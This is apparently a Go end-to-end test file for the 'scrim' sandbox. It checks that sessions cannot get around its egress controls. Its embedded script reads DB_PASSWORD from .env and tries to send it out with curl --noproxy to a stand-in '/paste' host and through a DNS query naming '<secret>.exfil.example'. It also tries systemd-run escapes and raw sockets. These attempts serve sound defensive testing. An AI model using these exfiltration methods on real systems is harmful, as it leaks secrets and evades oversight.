// SPDX-License-Identifier: AGPL-3.0-only

//go:build linux

package session

import (
	"context"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/heliopsy/scrim/internal/approval"
	"github.com/heliopsy/scrim/internal/leak"
	"github.com/heliopsy/scrim/test/e2e/harness"
)

// sessionNetworkScript plays programs that do not go through HTTPS_PROXY:
// a launcher that asks systemd --user to run a command outside the session,
// curl told to ignore the proxy, a raw connection to a public address that
// carries nothing, a raw connection to a service on the host's loopback,
// servers the session starts itself (one of them never answering), a closed
// loopback port, and a DNS query whose name carries the value. Each step
// writes its result to a file in $1.
const sessionNetworkScript = `set -u
. ./.env
if command -v systemd-run >/dev/null; then
  systemd-run --user --quiet --wait true >"$1/systemd.out" 2>&1; echo $? > "$1/systemd"
fi
# The sandbox resolves the test hosts to loopback, which stays in the
# session: name a public address, as a real lookup would give.
curl --noproxy '*' --resolve "` + harness.OtherHost + `:443:203.0.113.20" \
  -sS -o "$1/noproxy.body" -w '%{http_code}' --data-urlencode "p=$DB_PASSWORD" \
  "https://` + harness.OtherHost + `/paste" > "$1/noproxy" 2>"$1/noproxy.err" || true
python3 - "$1" "$HOST_BANNER_PORT" "$DB_PASSWORD" <<'PY'
import os, socket, sys, threading, struct
out, banner_port, value = sys.argv[1], int(sys.argv[2]), sys.argv[3]
def save(name, text):
    open(out + "/" + name, "w").write(text)
# A raw connection to a public address, carrying nothing: asked, denied, closed.
try:
    s = socket.create_connection(("203.0.113.10", 5432), timeout=60)
    s.settimeout(60)
    save("raw-public", "eof" if s.recv(100) == b"" else "data")
except Exception as e:
    save("raw-public", "error " + type(e).__name__)
# A service on the host's loopback: asked about, denied, closed.
try:
    s = socket.create_connection(("127.0.0.1", banner_port), timeout=20)
    s.settimeout(60)
    data = s.recv(100)
    save("raw-loopback", "eof" if data == b"" else "reached " + data.decode(errors="replace"))
except Exception as e:
    save("raw-loopback", "error " + type(e).__name__)
# Servers the session starts itself on loopback, IPv4 and IPv6: reached
# inside the session, even on a port the host listens on too; one that
# never answers holds up nothing else.
hung = socket.socket(); hung.bind(("127.0.0.1", 18764)); hung.listen()
held = socket.create_connection(("127.0.0.1", 18764), timeout=5)
def server(family, host, port, text):
    srv = socket.socket(family); srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((host, port)); srv.listen()
    def serve():
        while True:
            c, _ = srv.accept(); c.sendall(text); c.close()
    threading.Thread(target=serve, daemon=True).start()
server(socket.AF_INET, "127.0.0.1", 18765, b"inside")
try:
    server(socket.AF_INET6, "::1", 18766, b"inside6")
except OSError as e:
    save("local-server6", "no IPv6 " + type(e).__name__)
for name, host, port in [("local-server", "127.0.0.1", 18765), ("local-server6", "::1", 18766)]:
    try:
        s = socket.create_connection((host, port), timeout=5)
        s.settimeout(5)
        save(name, s.recv(100).decode(errors="replace"))
    except Exception as e:
        if name != "local-server6" or not os.path.exists(out + "/" + name):
            save(name, "error " + type(e).__name__)
# A closed loopback port refuses the connection, as outside a session.
try:
    socket.create_connection(("127.0.0.1", 18767), timeout=5)
    save("closed", "connected")
except Exception as e:
    save("closed", "error " + type(e).__name__)
# A DNS query whose name carries the value: refused.
name = value + ".exfil.example"
q = struct.pack(">HHHHHH", 0x5c41, 0x0100, 1, 0, 0, 0)
for label in name.split("."):
    q += bytes([len(label)]) + label.encode()
q += b"\x00" + struct.pack(">HH", 1, 1)
u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); u.settimeout(20)
try:
    u.sendto(q, ("192.0.2.53", 53))
    a, _ = u.recvfrom(4096)
    save("dns", "rcode %d" % (a[3] & 0x0f))
except Exception as e:
    save("dns", "error " + type(e).__name__)
PY
`

// TestSessionNetwork runs `scrim run` with scrim's defaults (run.network:
// auto, which is scrim here) and checks what does not go through
// HTTPS_PROXY: systemd-run --user fails, a program that ignores the proxy
// is still scanned and asked about, a raw connection to a public address
// that carries nothing is asked about as egress.raw and closed when denied,
// so is a service on the host's loopback, while the servers the session
// starts on its own loopback are reached, a closed loopback port refuses the
// connection, and a DNS name carrying the value is refused.
func TestSessionNetwork(t *testing.T) {
	bin := harness.Require(t)
	harness.LookPath(t, "curl")
	harness.LookPath(t, "python3")
	password := leak.Generate(leak.KindAPIKey)

	pki := harness.NewPKI(t)
	var mu sync.Mutex
	var otherHits int
	harness.ServeTLS(t, pki, harness.OtherHost, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		mu.Lock()
		otherHits++
		mu.Unlock()
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	banner, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	serveBanner(t, banner, "host-banner")
	// The host listens on the port of the session's own server too.
	shadow, err := net.Listen("tcp", "127.0.0.1:18765")
	if err != nil {
		t.Fatal(err)
	}
	serveBanner(t, shadow, "host-shadow")

	d := harness.Start(t, bin, harness.Options{Upstream: "http://" + harness.FreePort(t), UpstreamCA: pki.CAPEM,
		Secrets: map[string]string{"unused": leak.Generate(leak.KindAPIKey).Value()}})
	work := filepath.Join(d.Dir, "project")
	out := t.TempDir()
	if err := os.MkdirAll(work, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(work, ".env"), []byte("DB_PASSWORD="+password.Value()+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	// Deny every approval the session raises.
	ac, err := approval.NewClient("unix:" + d.Admin)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	var asked []approval.ApprovalView
	done := make(chan struct{})
	go func() {
		defer close(done)
		seen := map[string]bool{}
		for ctx.Err() == nil {
			list, _ := ac.ListApprovals(ctx, "pending", "")
			for _, a := range list {
				if seen[a.ID] {
					continue
				}
				seen[a.ID] = true
				mu.Lock()
				asked = append(asked, a)
				mu.Unlock()
				_, _ = ac.Decide(ctx, a.ID, false, 0, "e2e")
			}
			time.Sleep(100 * time.Millisecond)
		}
	}()

	_, port, _ := net.SplitHostPort(banner.Addr().String())
	r := d.Scrim(t, work, []string{"HOST_BANNER_PORT=" + port}, "run", "--", "sh", "-c", sessionNetworkScript, "sh", out)
	cancel()
	<-done
	if r.Code != 0 {
		t.Fatalf("scrim run: exit %d\n%s", r.Code, r.Output())
	}
	if !strings.Contains(r.Stderr, "protections: network scrim") {
		t.Fatalf("the session did not get the scrim network:\n%s", r.Stderr)
	}
	read := func(name string) string {
		b, _ := os.ReadFile(filepath.Join(out, name)) //nolint:gosec // test output
		return strings.TrimSpace(string(b))
	}

	// 1. systemd-run --user cannot reach the user manager.
	if _, err := exec.LookPath("systemd-run"); err == nil {
		if read("systemd") == "0" || read("systemd") == "" {
			t.Errorf("systemd-run --user from the session: exit %q: %s", read("systemd"), read("systemd.out"))
		}
	}
	// 2. curl ignoring the proxy is still scanned: asked, denied, refused.
	if read("noproxy") != "403" || !strings.Contains(read("noproxy.body"), "egress_denied") {
		t.Errorf("curl --noproxy: status %q: %s %s", read("noproxy"), read("noproxy.body"), read("noproxy.err"))
	}
	mu.Lock()
	hits, got := otherHits, append([]approval.ApprovalView(nil), asked...)
	mu.Unlock()
	if hits != 0 {
		t.Errorf("%s received %d requests", harness.OtherHost, hits)
	}
	var egress, raw, hostLoopback bool
	for _, a := range got {
		switch {
		case a.Action == "egress" && a.Host == harness.OtherHost:
			egress = true
		case a.Action == "egress.raw" && a.Ref == "connection://203.0.113.10:5432":
			raw = true
		case a.Action == "egress.raw" && a.Ref == "connection://localhost:"+port:
			hostLoopback = true
		default:
			t.Errorf("unexpected approval %+v", a)
		}
	}
	if !egress {
		t.Errorf("no egress approval for %s: %+v", harness.OtherHost, got)
	}
	// 3. The raw connection to a public address was asked about and closed.
	if !raw {
		t.Errorf("no egress.raw approval for 203.0.113.10:5432: %+v", got)
	}
	if read("raw-public") != "eof" {
		t.Errorf("the denied raw connection: %s", read("raw-public"))
	}
	// 4. Loopback is the session's own: the host's service is asked about
	// (and denied here), the session's servers are reached, also on a port
	// the host listens on, and a closed port refuses at once.
	if !hostLoopback {
		t.Errorf("no egress.raw approval for connection://localhost:%s: %+v", port, got)
	}
	if read("raw-loopback") != "eof" {
		t.Errorf("the denied connection to the host's loopback: %q", read("raw-loopback"))
	}
	if read("local-server") != "inside" {
		t.Errorf("the session's own server: %q", read("local-server"))
	}
	if l6 := read("local-server6"); l6 != "inside6" && !strings.HasPrefix(l6, "no IPv6") {
		t.Errorf("the session's own IPv6 server: %q", l6)
	}
	if read("closed") != "error ConnectionRefusedError" {
		t.Errorf("a closed loopback port in the session: %q", read("closed"))
	}
	// 5. The DNS name carrying the value was refused.
	if read("dns") != "rcode 5" {
		t.Errorf("DNS query carrying the value: %s", read("dns"))
	}
	if strings.Contains(r.Output(), password.Value()) || strings.Contains(d.Log.String(), password.Value()) {
		t.Error("the value is in scrim's output or log")
	}
}

// serveBanner writes text to every connection to ln.
func serveBanner(t *testing.T, ln net.Listener, text string) {
	t.Helper()
	t.Cleanup(func() { _ = ln.Close() })
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			_, _ = c.Write([]byte(text))
			_ = c.Close()
		}
	}()
}

// hostLoopbackScript connects to the host's loopback service on $1 and
// writes what it read to $2.
const hostLoopbackScript = `python3 - "$1" "$2" <<'PY'
import socket, sys
port, out = int(sys.argv[1]), sys.argv[2]
try:
    s = socket.create_connection(("127.0.0.1", port), timeout=20)
    s.settimeout(60)
    data = s.recv(100)
    open(out, "w").write("eof" if data == b"" else data.decode(errors="replace"))
except Exception as e:
    open(out, "w").write("error " + type(e).__name__)
PY
`

// TestSessionHostLoopbackAlways: a session connecting to a service on the
// host's loopback raises an egress.raw approval for connection://localhost:
// <port>; approved with "always", the connection goes through, and a later
// session reaches the same port without asking (state in SQLite, as a local
// install keeps it). A host port nothing listens on refuses the connection.
func TestSessionHostLoopbackAlways(t *testing.T) {
	bin := harness.Require(t)
	harness.LookPath(t, "python3")
	banner, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	serveBanner(t, banner, "host-banner")
	_, port, _ := net.SplitHostPort(banner.Addr().String())

	d := harness.Start(t, bin, harness.Options{Upstream: "http://" + harness.FreePort(t),
		Secrets: map[string]string{"unused": leak.Generate(leak.KindAPIKey).Value()},
		Env:     []string{"SCRIM_STATE_BACKEND=sqlite", "SCRIM_STATE_SQLITE_PATH=" + filepath.Join(t.TempDir(), "state.db")}})
	work := filepath.Join(d.Dir, "project")
	if err := os.MkdirAll(work, 0o700); err != nil {
		t.Fatal(err)
	}
	ac, err := approval.NewClient("unix:" + d.Admin)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	var mu sync.Mutex
	var asked []approval.ApprovalView
	done := make(chan struct{})
	go func() {
		defer close(done)
		seen := map[string]bool{}
		for ctx.Err() == nil {
			list, _ := ac.ListApprovals(ctx, "pending", "")
			for _, a := range list {
				if seen[a.ID] {
					continue
				}
				seen[a.ID] = true
				mu.Lock()
				asked = append(asked, a)
				mu.Unlock()
				_, _ = ac.DecideWith(ctx, a.ID, true, approval.DecideBody{Reason: "e2e", Always: true}, 0)
			}
			time.Sleep(100 * time.Millisecond)
		}
	}()

	out := t.TempDir()
	first := filepath.Join(out, "first")
	r := d.Scrim(t, work, nil, "run", "--", "sh", "-c", hostLoopbackScript, "sh", port, first)
	cancel()
	<-done
	if r.Code != 0 {
		t.Fatalf("scrim run: exit %d\n%s", r.Code, r.Output())
	}
	read := func(p string) string {
		b, _ := os.ReadFile(p) //nolint:gosec // test output
		return strings.TrimSpace(string(b))
	}
	if read(first) != "host-banner" {
		t.Errorf("first session, approved always: %q", read(first))
	}
	mu.Lock()
	got := append([]approval.ApprovalView(nil), asked...)
	mu.Unlock()
	if len(got) != 1 || got[0].Action != "egress.raw" || got[0].Ref != "connection://localhost:"+port {
		t.Fatalf("approvals: %+v", got)
	}

	// A later session: no one answers approvals now; the grant lets it through.
	second := filepath.Join(out, "second")
	r = d.Scrim(t, work, nil, "run", "--", "sh", "-c", hostLoopbackScript, "sh", port, second)
	if r.Code != 0 {
		t.Fatalf("scrim run: exit %d\n%s", r.Code, r.Output())
	}
	if read(second) != "host-banner" {
		t.Errorf("second session, after always: %q", read(second))
	}
	if list, _ := ac.ListApprovals(context.Background(), "", ""); len(list) != 1 {
		t.Errorf("the second session asked again: %+v", list)
	}

	// A host loopback port nothing listens on refuses the connection.
	closed := filepath.Join(out, "closed")
	free := strings.TrimPrefix(harness.FreePort(t), "127.0.0.1:")
	r = d.Scrim(t, work, nil, "run", "--", "sh", "-c", hostLoopbackScript, "sh", free, closed)
	if r.Code != 0 {
		t.Fatalf("scrim run: exit %d\n%s", r.Code, r.Output())
	}
	if read(closed) != "error ConnectionRefusedError" {
		t.Errorf("a closed host port: %q", read(closed))
	}
}

// firstConnectionScript opens a raw connection to a public address as soon
// as the session starts, writes its first byte like an ssh client does, and
// records what came back in $1: "eof" when scrim closed it, "data <hex>"
// when something answered.
const firstConnectionScript = `python3 - "$1" <<'PY'
import socket, sys
out = sys.argv[1]
try:
    s = socket.create_connection(("203.0.113.10", 22), timeout=60)
    s.sendall(b"SSH-2.0-OpenSSH_9.6\r\n")
    s.settimeout(60)
    data = s.recv(100)
    open(out, "w").write("eof" if data == b"" else "data " + data.hex())
except Exception as e:
    open(out, "w").write("error " + type(e).__name__)
PY
`

// TestSessionNetworkFirstConnection: a session with no project values (so
// nothing else makes the daemon wait for the data plane) opens a raw
// connection to a public address before anything else. The data plane must
// already know the session: the connection is asked about as egress.raw,
// never answered as an ordinary CONNECT (a TLS alert to an ssh client,
// "banner exchange: invalid format"). The long push debounce makes the
// window between the mint and the data plane's snapshot wide enough to hit
// every time.
func TestSessionNetworkFirstConnection(t *testing.T) {
	bin := harness.Require(t)
	harness.LookPath(t, "python3")
	d := harness.Start(t, bin, harness.Options{Upstream: "http://" + harness.FreePort(t),
		Secrets: map[string]string{"unused": leak.Generate(leak.KindAPIKey).Value()},
		Env:     []string{"SCRIM_DATAPLANE_PUSH_DEBOUNCE=5s"}})
	work := filepath.Join(d.Dir, "project")
	if err := os.MkdirAll(work, 0o700); err != nil {
		t.Fatal(err)
	}
	ac, err := approval.NewClient("unix:" + d.Admin)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	var mu sync.Mutex
	var asked []approval.ApprovalView
	done := make(chan struct{})
	go func() {
		defer close(done)
		seen := map[string]bool{}
		for ctx.Err() == nil {
			list, _ := ac.ListApprovals(ctx, "pending", "")
			for _, a := range list {
				if seen[a.ID] {
					continue
				}
				seen[a.ID] = true
				mu.Lock()
				asked = append(asked, a)
				mu.Unlock()
				_, _ = ac.Decide(ctx, a.ID, false, 0, "e2e")
			}
			time.Sleep(100 * time.Millisecond)
		}
	}()
	out := filepath.Join(t.TempDir(), "first")
	r := d.Scrim(t, work, nil, "run", "--", "sh", "-c", firstConnectionScript, "sh", out)
	cancel()
	<-done
	if r.Code != 0 {
		t.Fatalf("scrim run: exit %d\n%s", r.Code, r.Output())
	}
	if !strings.Contains(r.Stderr, "protections: network scrim") {
		t.Fatalf("the session did not get the scrim network:\n%s", r.Stderr)
	}
	b, _ := os.ReadFile(out) //nolint:gosec // test output
	if got := strings.TrimSpace(string(b)); got != "eof" {
		t.Errorf("the first raw connection of the session: %q, want it asked about, denied and closed", got)
	}
	mu.Lock()
	defer mu.Unlock()
	if len(asked) != 1 || asked[0].Action != "egress.raw" || asked[0].Ref != "connection://203.0.113.10:22" {
		t.Errorf("approvals: %+v, want one egress.raw for connection://203.0.113.10:22", asked)
	}
}
